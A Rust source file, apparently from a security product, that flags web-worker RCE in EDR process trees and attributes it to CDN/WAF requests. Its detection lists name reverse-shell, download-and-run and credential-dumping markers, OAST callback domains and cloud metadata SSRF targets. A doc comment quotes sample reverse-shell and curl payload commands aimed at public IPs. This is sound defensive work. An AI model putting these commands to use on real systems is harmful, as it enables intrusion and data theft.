// SPDX-License-Identifier: AGPL-3.0-or-later

//! Hard-Mode Web-to-EDR Process-Tree Breach Chain & 3-Tier Reverse Front-Door Attribution (`2.7.3-rc.1`).
//!
//! Designed primarily for the **89%+ of production environments that have NO load-balancer logs,
//! NO forwarded `CF-Ray`/`traceparent` headers, and NO manual CMDB** — only edge CDN/WAF HTTP logs
//! (Cloudflare, Akamai, WAF — OCSF `class_uid = 4002`) and backend Linux/Windows EDR process +
//! optional network telemetry (Sysmon, auditd, eBPF — OCSF `class_uid = 1007` / `4001`).
//!
//! # Two-Stage Architecture
//! 1. **EDR Process-Tree Breach Classifier ([`analyze_edr_process_chain`]):**
//!    Walks the PID -> PPID tree (cycle-safe, up to 5 hops) to separate **web-worker lineage**
//!    (`nginx`, `apache2`, `php-fpm`, `java`/`tomcat`, `node`, `gunicorn`, `w3wp.exe`, `dotnet`, …)
//!    from endless enterprise noise (Datadog/Nagios/Zabbix probes, Ansible/Puppet/WinRM, habitual
//!    app helpers like `convert`/`wkhtmltopdf`/`csc.exe`, and interactive SRE SSH/RDP sessions).
//!    Declares a `WebWorkerRce` breach only on a novel web-worker shell + multi-step recon/staging
//!    chain, repeated shell spawns, or high-risk RCE payload. Also classifies non-web intrusions
//!    (compromised SSH key, WMI lateral movement) as `NonWebBreach` so they alert at P0 while
//!    **strictly abstaining** from blaming unrelated CDN scanners.
//! 2. **3-Tier Reverse Front-Door Attribution ([`attribute_web_front_door`]):**
//!    - **Tier 1 (`ExactTraceOrLb`):** Opportunistic deterministic join when LB `upstream_host` +
//!      `CF-Ray`/`Akamai-GRN`/`X-Request-Id`/`traceparent` or `X-Forwarded-For` IS present.
//!    - **Tier 2A (`TimeSeriesPhaseLockIp` / `TimeSeriesPhaseLockRoute` — HARD MODE):**
//!      Strips WAF/403/404/429 scanner noise and phase-locks repeated shell spawn timestamps
//!      `[T_0, T_1, ...]` against preceding non-blocked CDN requests `[T_j - 2000ms, T_j + 150ms]`
//!      (tolerant of `150ms` NTP clock skew), with lag-variance consistency scoring and automatic
//!      route-based fallback for rotating-residential-IP webshells!
//!    - **Tier 2B (`SingleShotCausal` — HARD MODE):** For single-shot CVE -> persistent reverse
//!      shell exploits, scores non-blocked requests in `[T_0 - 3000ms, T_0 + 150ms]` across 7
//!      orthogonal signals (outbound `4001` or cmdline-extracted C2 IP/`/24`/ASN overlap, elevated
//!      HTTP `duration_ms`/TTFB, novel route/query param, `POST`/write method, tight causal lag,
//!      passively inferred vhost hint, low BotScore) with a strict runner-up abstention margin.
//!    - **Tier 3 (`Ambiguous` / `NoCausalWebMatch` / `NonWebOrigin`):** Fail-closed abstention —
//!      never guesses a random scanner or innocent user when evidence is tied or non-web.

use std::collections::{BTreeMap, BTreeSet, HashMap, HashSet};

use serde::{Deserialize, Serialize};
use utoipa::ToSchema;

/// Maximum bounded items persisted inside Postgres `front_door_attribution_json`.
pub const MAX_FRONT_DOOR_IPS: usize = 8;
pub const MAX_FRONT_DOOR_EVENT_UIDS: usize = 8;
pub const MAX_FRONT_DOOR_SOURCES: usize = 8;
pub const MAX_FRONT_DOOR_PROCESS_CHAIN: usize = 8;
pub const MAX_FRONT_DOOR_CANDIDATES: usize = 3;

/// Maximum tolerated clock skew where edge CDN timestamp appears slightly after backend EDR spawn.
pub const MAX_EDGE_CLOCK_SKEW_MS: i64 = 150;
/// Maximum causal lag for multi-command webshell phase-lock matching.
pub const MAX_WEBSHELL_CAUSAL_LAG_MS: i64 = 2_000;
/// Maximum causal lag for single-shot CVE -> reverse-shell matching.
pub const MAX_SINGLE_SHOT_CAUSAL_LAG_MS: i64 = 3_000;
/// Maximum causal lag for Tier-1 LB `upstream_host` match.
pub const MAX_LB_CAUSAL_LAG_MS: i64 = 5_000;

/// Compact process event input (OCSF `class_uid = 1007`) for process-tree analysis.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct EdrProcessEvent {
    pub event_uid: String,
    pub event_time_ms: i64,
    pub host: String,
    pub pid: u32,
    pub ppid: u32,
    pub name: String,
    pub parent_name: String,
    pub cmd_line: String,
    /// Parent process command line (`process.parent_process.cmd_line`) when available
    /// on the child event (critical for long-running Python/Node/Ruby/Java web workers
    /// whose own spawn event predates the 2m EDR lookback window).
    #[serde(default)]
    pub parent_cmd_line: String,
    pub user: String,
    /// True if `(parent_name, name)` was not seen in the host's habitual baseline.
    pub is_novel_pair: bool,
    /// True if `(parent_name, cmdline_skeleton)` was not seen in the host's habitual baseline.
    pub is_novel_cmd: bool,
}

/// Compact outbound network event (OCSF `class_uid = 4001`) from the victim host.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct EdrOutboundNetEvent {
    pub event_time_ms: i64,
    pub host: String,
    pub dst_ip: String,
    pub dst_port: u16,
    pub dst_asn: Option<u32>,
    pub process_name: String,
    pub pid: Option<u32>,
    /// True if `(host, dst_ip:dst_port)` is novel vs the host's habitual egress baseline.
    #[serde(default = "default_true")]
    pub is_novel: bool,
}

/// Compact DNS query event (OCSF `class_uid = 4003`) from a backend web server.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct EdrDnsQueryEvent {
    pub event_uid: String,
    pub event_time_ms: i64,
    pub host: String,
    pub query_hostname: String,
    pub process_name: String,
    /// True if `(host, registered_domain)` was not seen in the host's habitual DNS baseline.
    #[serde(default = "default_true")]
    pub is_novel_domain: bool,
    /// Fleet-wide prevalence host count for this registered domain (`Some(1)` = unique to this server!).
    #[serde(default)]
    pub fleet_prevalence_hosts: Option<u32>,
}

fn default_true() -> bool {
    true
}

/// Compact edge CDN / WAF / reverse-proxy HTTP event (OCSF `class_uid = 4002`).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct WebFrontDoorEvent {
    pub event_uid: String,
    pub event_time_ms: i64,
    pub source_type: String,
    pub vhost: String,
    pub method: String,
    pub path: String,
    pub query_string: String,
    pub client_ip: String,
    pub client_asn: Option<u32>,
    pub status_code: u16,
    pub disposition_id: u8,
    pub duration_ms: Option<u64>,
    pub bot_score: Option<u8>,
    pub trace_id: Option<String>,
    /// True if `(vhost, route)` is already admitted as normal traffic in the host's Web route baseline.
    pub route_admitted: bool,
}

/// Optional load-balancer / reverse-proxy hop event when available (~11% of environments).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct LbHopEvent {
    pub event_time_ms: i64,
    pub source_type: String,
    pub upstream_host: String,
    pub vhost: String,
    pub xff_ip: String,
    pub method: String,
    pub path: String,
    pub status_code: u16,
    pub trace_id: Option<String>,
}

/// Classification of the backend EDR process / DNS / SSRF chain.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, ToSchema)]
#[serde(rename_all = "snake_case")]
pub enum EdrBreachKind {
    /// Benign enterprise noise (monitoring agents, config mgmt, habitual app helpers, SRE SSH/RDP, habitual DNS/egress).
    BenignEnterpriseNoise,
    /// Novel web-worker -> shell/interpreter -> recon/staging chain or high-risk web RCE payload.
    WebWorkerRce,
    /// Web server making strange OOB DNS callbacks (OAST/Collaborator/canary/rare high-entropy domain),
    /// cloud IMDS SSRF (`169.254.169.254`), JNDI/LDAP (`1389`), or novel internal-service SSRF.
    SsrfOobCallback,
    /// Genuine host intrusion NOT originating from a web worker (e.g. compromised SSH, WMI/PsExec).
    NonWebBreach,
}

/// One compact step in the reconstructed backend process kill-chain.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct ProcessChainStep {
    pub parent: String,
    pub process: String,
    pub user: String,
    pub event_time_ms: i64,
}

/// One distinct web-worker shell/interpreter spawn timestamp used for time-series phase-locking.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ShellSpawnPoint {
    pub shell_pid: u32,
    pub shell_name: String,
    pub web_worker_name: String,
    pub event_time_ms: i64,
}

/// Result of classifying a backend host's recent EDR process tree.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct EdrProcessChainAnalysis {
    pub kind: EdrBreachKind,
    pub web_worker_name: Option<String>,
    pub shell_spawns: Vec<ShellSpawnPoint>,
    pub recon_commands: Vec<String>,
    pub high_risk_payload: bool,
    pub process_chain: Vec<ProcessChainStep>,
    /// Public IPv4 literals extracted from attacker command lines (fallback C2 signal when `4001` is absent).
    pub cmdline_public_ips: Vec<String>,
    /// Passively inferred vhost/app hints from IIS app-pool names, web roots, Java args, and hostname.
    pub inferred_vhosts: Vec<String>,
    /// Strange callback targets (OAST domains, IMDS IPs, novel external callback domains/IPs)
    /// used both for direct CDN query-string echo matching and evidence reporting.
    pub callback_targets: Vec<String>,
}

/// Attribution outcome status persisted on `baseline_episodes.front_door_attribution_json`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, ToSchema)]
#[serde(rename_all = "snake_case")]
pub enum FrontDoorStatus {
    /// Confidently attributed to a specific web front-door request/session.
    Attributed,
    /// Web-origin RCE confirmed, but multiple non-blocked requests tied (fail-closed abstention).
    Ambiguous,
    /// Web-origin RCE confirmed, but no plausible non-blocked web request existed in the causal window.
    NoCausalWebMatch,
    /// Confirmed EDR breach from non-web parent lineage (SSH/WMI/cron) — intentionally abstained.
    NonWebOrigin,
}

/// Which physical attribution tier produced the link.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, ToSchema)]
#[serde(rename_all = "snake_case")]
pub enum FrontDoorTier {
    ExactTraceOrLb,
    TimeseriesPhaseLockIp,
    TimeseriesPhaseLockRoute,
    SingleShotCausal,
    None,
}

/// Compact candidate preview surfaced when `status == Ambiguous` (bounded at 3 items, zero raw headers/PII).
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct FrontDoorCandidate {
    pub vhost: String,
    pub method: String,
    pub route: String,
    pub client_ip: String,
    pub lag_ms: i64,
    pub score: f64,
}

/// Compact, PII-free, source-RBAC-aware reverse front-door attribution summary persisted on
/// `baseline_episodes.front_door_attribution_json` and returned by `/api/baselines/episodes*`.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct FrontDoorAttribution {
    pub status: FrontDoorStatus,
    pub tier: FrontDoorTier,
    pub confidence: f64,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub vhost: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub method: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub route: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub web_worker: Option<String>,
    #[serde(default)]
    pub attacker_ips: Vec<String>,
    #[serde(default)]
    pub trigger_event_uids: Vec<String>,
    /// Source types of the attributed web/LB events (enforced against caller source-RBAC before returning!).
    #[serde(default)]
    pub trigger_sources: Vec<String>,
    #[serde(default)]
    pub process_chain: Vec<ProcessChainStep>,
    pub scanners_filtered: u32,
    pub candidate_count: u32,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub ambiguous_candidates: Vec<FrontDoorCandidate>,
    pub evidence_summary: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum LineageKind {
    WebWorker,
    NonWebAdminOrAgent,
    Other,
}

fn normalize_proc_basename(raw: &str) -> String {
    let trimmed = raw.trim().trim_matches('"').trim_matches('\'');
    let base = trimmed
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or(trimmed)
        .to_ascii_lowercase();
    base
}

fn is_web_worker_process(name_lower: &str, cmd_lower: &str, user_lower: &str) -> bool {
    if matches!(
        name_lower,
        "nginx"
            | "openresty"
            | "apache2"
            | "httpd"
            | "httpd.exe"
            | "w3wp.exe"
            | "w3wp"
            | "iisexpress.exe"
            | "wsusservice.exe"
            | "crushftpservice.exe"
            | "umworkerprocess.exe"
            | "java"
            | "java.exe"
            | "catalina"
            | "jetty"
            | "wildfly"
            | "glassfish"
            | "node"
            | "node.exe"
            | "gunicorn"
            | "uwsgi"
            | "caddy"
            | "envoy"
            | "traefik"
            | "dotnet"
            | "dotnet.exe"
            | "puma"
            | "passenger"
            | "ruby"
            | "coldfusion"
            | "coldfusion.exe"
    ) {
        return true;
    }
    if name_lower.starts_with("php-fpm")
        || name_lower.starts_with("tomcat")
        || name_lower.starts_with("jboss")
        || name_lower.starts_with("weblogic")
        || name_lower.starts_with("php-cgi")
    {
        return true;
    }
    // Python WSGI/ASGI app servers (uvicorn, gunicorn, django, flask, fastapi)
    if (name_lower.starts_with("python"))
        && (cmd_lower.contains("uvicorn")
            || cmd_lower.contains("gunicorn")
            || cmd_lower.contains("manage.py runserver")
            || cmd_lower.contains("flask run")
            || cmd_lower.contains("wsgi")
            || cmd_lower.contains("asgi")
            || cmd_lower.contains("fastapi"))
    {
        return true;
    }
    // Fallback web service accounts when intermediate wrapper obscured parent name
    if user_lower.starts_with("iis apppool\\")
        || matches!(
            user_lower,
            "www-data" | "nginx" | "apache" | "tomcat" | "wwwrun" | "http"
        )
    {
        // Only treat the worker itself (not arbitrary cron/systemd jobs) as web worker
        return matches!(name_lower, "php" | "php8.2" | "perl" | "cgi");
    }
    false
}

fn is_non_web_admin_or_agent(name_lower: &str) -> bool {
    matches!(
        name_lower,
        "sshd"
            | "explorer.exe"
            | "userinit.exe"
            | "datadog-agent"
            | "datadog-agent.exe"
            | "zabbix_agentd"
            | "zabbix_agent2"
            | "nrpe"
            | "nagios"
            | "newrelic-infra"
            | "wsmprovhost.exe"
            | "winrshost.exe"
            | "ansible"
            | "ansible-playbook"
            | "puppet"
            | "chef-client"
            | "salt-minion"
            | "cron"
            | "crond"
            | "systemd"
            | "services.exe"
            | "ssm-agent-worker"
            | "waagent"
    )
}

fn is_shell_or_rce_interpreter(name_lower: &str, cmd_lower: &str) -> bool {
    if matches!(
        name_lower,
        "sh" | "bash"
            | "dash"
            | "zsh"
            | "ash"
            | "ksh"
            | "cmd.exe"
            | "powershell.exe"
            | "pwsh.exe"
            | "cscript.exe"
            | "wscript.exe"
            | "mshta.exe"
            | "nc"
            | "ncat"
            | "socat"
    ) {
        return true;
    }
    if (name_lower.starts_with("python") || name_lower == "perl" || name_lower == "ruby")
        && (cmd_lower.contains(" -c ") || cmd_lower.contains(" -e "))
    {
        return true;
    }
    if name_lower.starts_with("php") && cmd_lower.contains(" -r ") {
        return true;
    }
    false
}

fn is_recon_or_staging_cmd(name_lower: &str, cmd_lower: &str) -> bool {
    if matches!(
        name_lower,
        "whoami"
            | "whoami.exe"
            | "hostname"
            | "hostname.exe"
            | "id"
            | "uname"
            | "ipconfig.exe"
            | "net.exe"
            | "net1.exe"
            | "nltest.exe"
            | "systeminfo.exe"
            | "curl"
            | "curl.exe"
            | "wget"
            | "certutil.exe"
            | "bitsadmin.exe"
            | "outflank-dumpert.exe"
            | "procdump.exe"
            | "procdump64.exe"
            | "ntdsutil.exe"
            | "vssadmin.exe"
            | "sharpview.exe"
            | "linpeas.sh"
    ) {
        return true;
    }
    if name_lower == "cat"
        && (cmd_lower.contains("/etc/passwd")
            || cmd_lower.contains("/etc/shadow")
            || cmd_lower.contains(".env")
            || cmd_lower.contains("/proc/"))
    {
        return true;
    }
    false
}

fn is_high_risk_rce_payload(name_lower: &str, cmd_lower: &str) -> bool {
    if matches!(
        name_lower,
        "outflank-dumpert.exe"
            | "procdump.exe"
            | "procdump64.exe"
            | "ntdsutil.exe"
            | "vssadmin.exe"
            | "sharpview.exe"
            | "mimikatz.exe"
    ) {
        return true;
    }
    const PATTERNS: &[&str] = &[
        "/dev/tcp/",
        "/dev/udp/",
        " -ec ",
        " -enc ",
        " -encodedcommand ",
        "-executionpolicy bypass",
        "-ep bypass",
        "downloadstring(",
        "invoke-expression",
        "| sh",
        "|sh",
        "| bash",
        "|bash",
        " -e /bin/",
        "linpeas",
        "dumpert",
        "ntdsutil",
        "vssadmin",
        "-urlcache",
        "bitsadmin /transfer",
        "bitsadmin.exe /transfer",
        "mkfifo ",
        "0>&1",
        "bash -i",
        "sh -i",
        "import socket",
        "fsockopen(",
        "curl -s http://",
        "wget -q http://",
        "mshta http",
    ];
    PATTERNS.iter().any(|p| cmd_lower.contains(p))
}

/// Extract distinct inline recon/staging tokens executed inside a novel web-worker shell
/// command line (e.g. `cmd.exe /c whoami`, `cmd.exe /c "whoami;net user /domain; ipconfig /all"`,
/// `/bin/sh -c id`) so real single-command webshell/CVE recon bursts are caught cleanly while
/// habitual business helpers (`pdfgen.bat`, `healthcheck.sh`) are untouched.
fn extract_inline_shell_recon_tokens(cmd_lower: &str) -> Vec<&'static str> {
    const INLINE_MARKERS: &[(&str, &str)] = &[
        ("whoami", "whoami"),
        ("net user", "net_user"),
        ("net group", "net_group"),
        ("net localgroup", "net_localgroup"),
        ("nltest", "nltest"),
        ("ipconfig", "ipconfig"),
        ("systeminfo", "systeminfo"),
        ("certutil", "certutil"),
        ("bitsadmin", "bitsadmin"),
        ("/etc/passwd", "etc_passwd"),
        ("/etc/shadow", "etc_shadow"),
        ("uname -a", "uname"),
    ];
    let mut found = Vec::new();
    for &(needle, tag) in INLINE_MARKERS {
        if cmd_lower.contains(needle) {
            found.push(tag);
        }
    }
    // Exact word match for bare `id` / `hostname` inside `-c` / `/c` shell arguments
    let words: Vec<&str> = cmd_lower
        .split(|c: char| !c.is_ascii_alphanumeric() && c != '_' && c != '-' && c != '/')
        .filter(|w| !w.is_empty())
        .collect();
    if words.iter().any(|&w| w == "id" || w == "/usr/bin/id" || w == "/bin/id") {
        found.push("id");
    }
    if words.iter().any(|&w| w == "hostname" || w == "hostname.exe") {
        found.push("hostname");
    }
    found
}

fn parse_ipv4_octets(s: &str) -> Option<[u8; 4]> {
    let mut parts = s.split('.');
    let a: u8 = parts.next()?.parse().ok()?;
    let b: u8 = parts.next()?.parse().ok()?;
    let c: u8 = parts.next()?.parse().ok()?;
    let d: u8 = parts.next()?.parse().ok()?;
    if parts.next().is_some() {
        return None;
    }
    Some([a, b, c, d])
}

fn is_public_ipv4(ip: [u8; 4]) -> bool {
    !(ip[0] == 10
        || ip[0] == 127
        || ip[0] == 0
        || (ip[0] == 172 && (16..=31).contains(&ip[1]))
        || (ip[0] == 192 && ip[1] == 168)
        || (ip[0] == 169 && ip[1] == 254)
        || (ip[0] == 100 && (64..=127).contains(&ip[1]))
        || ip[0] >= 224)
}

fn ipv4_prefix24(ip: &str) -> Option<String> {
    let oct = parse_ipv4_octets(ip)?;
    Some(format!("{}.{}.{}", oct[0], oct[1], oct[2]))
}

/// Extract public IPv4 addresses embedded inside attacker command lines
/// (e.g. `bash -i >& /dev/tcp/193.32.160.12/4444`, `curl http://185.220.101.10/s2.sh`).
pub fn extract_public_ipv4s_from_cmdline(cmd: &str) -> Vec<String> {
    let mut out = BTreeSet::new();
    for raw in cmd.split(|c: char| !c.is_ascii_digit() && c != '.') {
        if raw.len() < 7 || raw.len() > 15 {
            continue;
        }
        if let Some(oct) = parse_ipv4_octets(raw) {
            if is_public_ipv4(oct) {
                out.insert(format!("{}.{}.{}.{}", oct[0], oct[1], oct[2], oct[3]));
                if out.len() >= 8 {
                    break;
                }
            }
        }
    }
    out.into_iter().collect()
}

/// Passively infer vhost/app-pool hints from backend host EDR telemetry (zero CMDB required!).
pub fn infer_vhost_hints(events: &[EdrProcessEvent]) -> Vec<String> {
    let mut hints = BTreeSet::new();
    for ev in events {
        let user_l = ev.user.trim().to_ascii_lowercase();
        if let Some(pool) = user_l.strip_prefix("iis apppool\\") {
            let p = pool.trim();
            if p.len() >= 3 && p != "defaultapppool" {
                hints.insert(p.to_string());
            }
        }
        for raw_cmd in [&ev.cmd_line, &ev.parent_cmd_line] {
            if raw_cmd.trim().is_empty() {
                continue;
            }
            let cmd_l = raw_cmd.to_ascii_lowercase();
            for marker in [
                "/var/www/",
                "/srv/www/",
                "/etc/nginx/sites-enabled/",
                "/etc/apache2/sites-enabled/",
                "webapps/",
            ] {
                if let Some(pos) = cmd_l.find(marker) {
                    let tail = &cmd_l[pos + marker.len()..];
                    let seg = tail
                        .split(['/', ' ', '"', '\'', ';'])
                        .next()
                        .unwrap_or("")
                        .trim();
                    if seg.len() >= 3 && seg != "html" && seg != "default" {
                        hints.insert(seg.to_string());
                    }
                }
            }
            // Extract `-ap <pool>` from IIS w3wp.exe args
            let toks: Vec<&str> = cmd_l.split_whitespace().collect();
            for win in toks.windows(2) {
                if win[0] == "-ap" || win[0] == "--vhost" || win[0] == "--server-name" {
                    let v = win[1].trim_matches(|c| c == '"' || c == '\'');
                    if v.len() >= 3 && v != "defaultapppool" {
                        hints.insert(v.to_string());
                    }
                }
            }
        }
        // Hostname semantic slug (e.g. `web-shop-01` -> `shop`)
        let host_l = ev.host.trim().to_ascii_lowercase();
        for tok in host_l.split(['-', '.', '_']) {
            if tok.len() >= 3
                && !tok.bytes().all(|b| b.is_ascii_digit())
                && !matches!(
                    tok,
                    "web" | "srv" | "app" | "prod" | "prd" | "stg" | "dev" | "lnx" | "win"
                        | "iis" | "corp" | "local" | "internal" | "example" | "com" | "net"
                )
            {
                hints.insert(tok.to_string());
            }
        }
    }
    hints.into_iter().take(12).collect()
}

fn vhost_matches_hint(vhost_lower: &str, hints: &[String]) -> bool {
    if vhost_lower.is_empty() || hints.is_empty() {
        return false;
    }
    hints.iter().any(|h| {
        !h.is_empty() && (vhost_lower == h.as_str() || vhost_lower.contains(h.as_str()))
    })
}

/// Analyze a backend host's recent EDR process events (`class_uid = 1007`) to distinguish
/// true Web-Worker RCE breach chains and non-web host intrusions from endless enterprise noise.
pub fn analyze_edr_process_chain(events: &[EdrProcessEvent]) -> EdrProcessChainAnalysis {
    let mut sorted: Vec<&EdrProcessEvent> = events.iter().collect();
    sorted.sort_by_key(|e| (e.event_time_ms, e.pid));

    let by_pid: HashMap<u32, &EdrProcessEvent> = sorted.iter().map(|e| (e.pid, *e)).collect();

    // Walk up to 5 hops in PID -> PPID tree to identify root lineage and outermost shell spawn.
    let resolve_lineage = |start_pid: u32| -> (LineageKind, Option<String>, Option<ShellSpawnPoint>) {
        let mut cur_pid = start_pid;
        let mut visited = HashSet::with_capacity(6);
        let mut shell_point: Option<ShellSpawnPoint> = None;

        for _ in 0..5 {
            let Some(&node) = by_pid.get(&cur_pid) else {
                break;
            };
            if !visited.insert(cur_pid) {
                break;
            }
            let pname = normalize_proc_basename(&node.name);
            let ppname = normalize_proc_basename(&node.parent_name);
            let cmd_l = node.cmd_line.to_ascii_lowercase();
            let user_l = node.user.to_ascii_lowercase();

            if is_shell_or_rce_interpreter(&pname, &cmd_l) {
                shell_point = Some(ShellSpawnPoint {
                    shell_pid: node.pid,
                    shell_name: pname.clone(),
                    web_worker_name: ppname.clone(),
                    event_time_ms: node.event_time_ms,
                });
            }

            // Always test the PARENT process with the PARENT's command line (from
            // `process.parent_process.cmd_line` or the parent PID event in `by_pid`),
            // NEVER the child's command line!
            let parent_node = by_pid.get(&node.ppid).copied();
            let parent_cmd_l = if !node.parent_cmd_line.trim().is_empty() {
                node.parent_cmd_line.to_ascii_lowercase()
            } else if let Some(pn) = parent_node {
                pn.cmd_line.to_ascii_lowercase()
            } else {
                String::new()
            };
            let parent_user_l = parent_node
                .map(|pn| pn.user.to_ascii_lowercase())
                .filter(|u| !u.is_empty())
                .unwrap_or_else(|| user_l.clone());

            if is_web_worker_process(&ppname, &parent_cmd_l, &parent_user_l) {
                let sp = shell_point.map(|mut s| {
                    s.web_worker_name = ppname.clone();
                    s
                });
                return (LineageKind::WebWorker, Some(ppname), sp);
            }
            if is_non_web_admin_or_agent(&ppname) {
                return (LineageKind::NonWebAdminOrAgent, Some(ppname), shell_point);
            }
            if node.ppid == 0 || node.ppid == cur_pid {
                break;
            }
            cur_pid = node.ppid;
        }
        (LineageKind::Other, None, shell_point)
    };

    let mut shell_spawns_map: BTreeMap<u32, ShellSpawnPoint> = BTreeMap::new();
    let mut recon_cmds: BTreeSet<String> = BTreeSet::new();
    let mut web_worker_name: Option<String> = None;
    let mut web_high_risk = false;
    let mut non_web_high_risk = false;
    let mut non_web_wmi_shell = false;
    let mut chain_steps: Vec<ProcessChainStep> = Vec::new();
    let mut cmdline_ips: BTreeSet<String> = BTreeSet::new();

    for ev in &sorted {
        let pname = normalize_proc_basename(&ev.name);
        let ppname = normalize_proc_basename(&ev.parent_name);
        let cmd_l = ev.cmd_line.to_ascii_lowercase();
        let is_novel = ev.is_novel_pair || ev.is_novel_cmd;
        let is_hr = is_high_risk_rce_payload(&pname, &cmd_l);

        let (lineage, root_parent, shell_pt) = resolve_lineage(ev.pid);

        match lineage {
            LineageKind::WebWorker => {
                if !is_novel && !is_hr {
                    continue;
                }
                if web_worker_name.is_none() {
                    web_worker_name = root_parent.clone();
                }
                for ip in extract_public_ipv4s_from_cmdline(&ev.cmd_line) {
                    cmdline_ips.insert(ip);
                }
                let is_shell = is_shell_or_rce_interpreter(&pname, &cmd_l);
                let is_recon = is_recon_or_staging_cmd(&pname, &cmd_l);

                if is_shell {
                    let sp = shell_pt.unwrap_or(ShellSpawnPoint {
                        shell_pid: ev.pid,
                        shell_name: pname.clone(),
                        web_worker_name: root_parent.unwrap_or_else(|| ppname.clone()),
                        event_time_ms: ev.event_time_ms,
                    });
                    shell_spawns_map.entry(sp.shell_pid).or_insert(sp);
                } else if (is_recon || is_hr) && shell_pt.is_some() {
                    let sp = shell_pt.unwrap();
                    shell_spawns_map.entry(sp.shell_pid).or_insert(sp);
                } else if is_recon || is_hr {
                    // Direct shell-less RCE / recon executed straight by web worker
                    // (e.g. Java `Runtime.exec("whoami")`, Node `execFile`, PHP `proc_open`,
                    // or direct high-risk payload without intermediate sh/cmd.exe).
                    // Single transient recon probes still stay suppressed because
                    // `web_rce_breach` requires `recon_cmds >= 2 || shell_spawns >= 2 || web_high_risk`.
                    shell_spawns_map.entry(ev.pid).or_insert(ShellSpawnPoint {
                        shell_pid: ev.pid,
                        shell_name: pname.clone(),
                        web_worker_name: root_parent.unwrap_or_else(|| ppname.clone()),
                        event_time_ms: ev.event_time_ms,
                    });
                }

                if is_recon {
                    recon_cmds.insert(pname.clone());
                }
                if is_shell {
                    for tok in extract_inline_shell_recon_tokens(&cmd_l) {
                        recon_cmds.insert(tok.to_string());
                    }
                }
                if is_hr {
                    web_high_risk = true;
                }
                if (is_shell || is_recon || is_hr) && chain_steps.len() < MAX_FRONT_DOOR_PROCESS_CHAIN
                {
                    chain_steps.push(ProcessChainStep {
                        parent: ppname,
                        process: pname,
                        user: ev.user.clone(),
                        event_time_ms: ev.event_time_ms,
                    });
                }
            }
            LineageKind::NonWebAdminOrAgent | LineageKind::Other => {
                if !is_novel && !is_hr {
                    continue;
                }
                if is_hr {
                    non_web_high_risk = true;
                }
                if ppname == "wmiprvse.exe" && is_shell_or_rce_interpreter(&pname, &cmd_l) {
                    non_web_wmi_shell = true;
                }
                if (is_hr || (ppname == "wmiprvse.exe" && is_shell_or_rce_interpreter(&pname, &cmd_l)))
                    && chain_steps.len() < MAX_FRONT_DOOR_PROCESS_CHAIN
                {
                    chain_steps.push(ProcessChainStep {
                        parent: ppname,
                        process: pname,
                        user: ev.user.clone(),
                        event_time_ms: ev.event_time_ms,
                    });
                }
            }
        }
    }

    let mut shell_spawns: Vec<ShellSpawnPoint> = shell_spawns_map.into_values().collect();
    shell_spawns.sort_by_key(|s| (s.event_time_ms, s.shell_pid));

    // Require either:
    //   - multiple distinct recon commands,
    //   - multiple distinct web-worker shell spawns,
    //   - a high-risk RCE payload, OR
    //   - a novel web-worker shell spawning an explicit inline recon/identity command
    //     (e.g. `crushftpservice.exe -> cmd.exe /c whoami`, `wsusservice.exe -> cmd.exe /c whoami;...`).
    // Single bare shell spawns without recon or habitual legacy helpers (`is_novel == false`) stay suppressed!
    let web_rce_breach = !shell_spawns.is_empty()
        && (recon_cmds.len() >= 2
            || shell_spawns.len() >= 2
            || web_high_risk
            || (!recon_cmds.is_empty() && chain_steps.iter().any(|s| is_shell_or_rce_interpreter(&s.process, ""))));
    let non_web_breach = non_web_high_risk || non_web_wmi_shell;

    let kind = if web_rce_breach {
        EdrBreachKind::WebWorkerRce
    } else if non_web_breach {
        EdrBreachKind::NonWebBreach
    } else {
        EdrBreachKind::BenignEnterpriseNoise
    };

    EdrProcessChainAnalysis {
        kind,
        web_worker_name,
        shell_spawns,
        recon_commands: recon_cmds.into_iter().collect(),
        high_risk_payload: web_high_risk || non_web_high_risk,
        process_chain: chain_steps,
        cmdline_public_ips: cmdline_ips.into_iter().collect(),
        inferred_vhosts: infer_vhost_hints(events),
        callback_targets: Vec::new(),
    }
}

/// Known OAST, blind-SSRF, canary, and ad-hoc callback / tunnel service suffixes.
const KNOWN_OAST_CALLBACK_SUFFIXES: &[&str] = &[
    "oast.pro",
    "oast.live",
    "oast.site",
    "oast.online",
    "oast.fun",
    "oast.me",
    "oastify.com",
    "interact.sh",
    "interactsh.com",
    "burpcollaborator.net",
    "canarytokens.com",
    "dnslog.cn",
    "ceye.io",
    "webhook.site",
    "pipedream.net",
    "requestrepo.com",
    "requestbin.net",
    "beeceptor.com",
    "ngrok.io",
    "ngrok-free.app",
    "trycloudflare.com",
    "localtunnel.me",
    "serveo.net",
    "burpcollaborator.com",
];

/// Cloud Instance Metadata Service (IMDS) endpoints targeted by SSRF.
const IMDS_TARGETS: &[&str] = &[
    "169.254.169.254",
    "169.254.170.2",
    "100.100.100.200",
    "metadata.google.internal",
    "metadata.goog",
];

fn is_known_oast_domain(host_lower: &str) -> bool {
    let trimmed = host_lower.trim_end_matches('.');
    KNOWN_OAST_CALLBACK_SUFFIXES
        .iter()
        .any(|suf| trimmed == *suf || trimmed.ends_with(&format!(".{suf}")))
}

